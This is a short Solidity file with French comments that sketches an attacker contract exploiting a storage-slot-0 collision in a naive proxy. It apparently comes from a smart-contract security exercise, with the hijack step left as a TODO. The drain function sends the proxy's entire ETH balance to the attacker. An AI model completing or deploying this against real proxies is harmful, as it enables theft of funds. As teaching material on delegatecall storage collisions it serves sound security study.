// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IPing {
    function ping() external;
}

/// @title ProxyHijacker — détourne un NaiveProxy grâce à la collision de slot 0
/// @dev 1) hijack() : appelle ping() via le proxy → slot 0 (= implementation) reçoit
///         address(this) ;
///      2) drain() appelé SUR LE PROXY s'exécute alors en delegatecall dans le
///         contexte du proxy et envoie tout son ETH à l'attaquant.
contract ProxyHijacker {
    address public immutable attacker; // immutable : stocké dans le bytecode, lisible en delegatecall

    constructor() {
        attacker = msg.sender;
    }

    function hijack(address proxy) external {
        // TODO : faire écrire address(this) dans le slot 0 du proxy
    }

    function drain() external {
        (bool ok, ) = attacker.call{value: address(this).balance}("");
        require(ok, "drain failed");
    }
}
